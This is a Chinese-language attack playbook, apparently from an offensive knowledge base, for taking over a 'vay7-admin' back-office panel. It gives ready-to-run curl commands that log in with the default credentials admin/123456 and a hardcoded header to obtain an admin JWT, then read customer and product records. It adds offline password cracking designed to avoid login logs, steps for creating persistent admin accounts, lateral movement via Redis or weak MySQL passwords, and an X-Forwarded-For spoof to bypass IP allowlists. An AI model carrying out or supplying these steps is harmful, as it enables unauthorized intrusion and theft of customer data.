# vay7-admin 默认弱口令 → 管理员 JWT 接管（:8895）

## 0. 前置
- 目标：`http://<IP>:8895/vay7-admin`（独立端口，明文 HTTP，裸 IP 直连，无需 Host/SNI）
- 零凭据起步；无验证码、无失败锁定、无 IP 白名单（本实例）
- 本机有系统代理必须 `curl --noproxy '*'`，否则代理挑战页会造出假 200 / 假 JSON

## 1. 指纹
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' http://T:8895/vay7-admin/
# 后台 SPA 外壳；接口前缀统一 /vay7-admin/api/<模块>/v1/<动作>
```

## 2. 登录（核心一发）
```bash
curl -sS --noproxy '*' -D- \
  -H 'Content-Type: application/json' \
  -H 'encryptKey: 0123456789abcdef' \
  -X POST http://T:8895/vay7-admin/api/login/v1/login \
  -d '{"loginAccount":"admin","passWord":"123456"}'
```

成功回显：
```json
HTTP/1.1 200
{"code":200,"msg":"成功！","data":{
  "userId":"<32 位 hex>",
  "loginAccount":"admin",
  "authorization":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.<payload>.<sig>"
}}
```
- `authorization` 头部 base64 解出即 `{"typ":"JWT","alg":"HS256"}` → Bearer token
- `encryptKey` 是前端硬编码的固定请求头（实测 `0123456789abcdef`），不是 per-session 密钥
- 失败口径：`4001` 账号不存在 / `4002` 口令错误 / 解密类报错基本是 `encryptKey` 头缺失或被改

## 3. 验证会话权限（读后台业务数据）
```bash
TOKEN='eyJ...'
UID='<login 返回的 data.userId>'

curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -X POST http://T:8895/vay7-admin/api/customer/v1/list \
  -d "{\"userId\":\"$UID\",\"pageNum\":1,\"pageSize\":3}"

curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -X POST http://T:8895/vay7-admin/api/commodity/v1/list \
  -d "{\"userId\":\"$UID\",\"pageNum\":1,\"pageSize\":3}"
```

判据：两接口均 `{"code":200,"msg":"成功！","data":{"records":[...]}}` 且 records 非空
（customer 记录含 id / 名称 / 头像对象存储 URL；commodity 记录含机型串）。
`userId` 必须与 token 内的用户一致，否则回「当前登录过期」。

## 4. 口令算法与离线核定（有库读权限时）
管理库 `vay7.admin_user_info` 字段：`login_account` / `salt` / `pass_word`。

```python
# base64(SHA256(salt字符串 + 明文))，salt 按字符串直接拼接，不是字节级 HMAC
import hashlib, base64
def h(salt, pwd):
    return base64.b64encode(hashlib.sha256((salt + pwd).encode()).digest()).decode()
```

```sql
SELECT login_account, salt, pass_word FROM vay7.admin_user_info;
```

拿库值对候选项（123456 / admin123 / 888888 / 站点名+年份 等小字典）逐个复算，相等即命中。
该路线**不发登录请求、不落登录日志**，是纯离线核定。同族案例与更多默认口令规律见 kb#39627。

## 5. 影响与升级路径
- 后台接管：客户清单、商品清单、客服配置等 /api/**/list 均可读写；
- 同族后台常带管理员增删改 / 重置口令 / GooglePin / 白名单写接口 → 可自建永久账号；
- 若同机能读到 Redis（`vay7-admin:token:*` 活体会话）或 3306 弱口令，可横向扩到同运营方其它后台（参考 kb#39557 / kb#39604）。

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 假 200 / HTML 返回 | 走了系统代理，加 `--noproxy '*'` |
| 4xx「解密失败/参数错误」 | `encryptKey` 头缺失或值不对（换版本可能不同，从前端 JS 里取） |
| `4102 未添加IP白名单` | 该实例开了后台 IP 白名单，尝试 `X-Forwarded-For: 127.0.0.1`（同族见 kb#39604） |
| `4000 当前登录过期` | token 与 `userId` 不配对，或 token 已过期，重新登录 |
| 口令正确仍失败 | 账号被锁 / 该账号已被改密，改走离线库值复算 |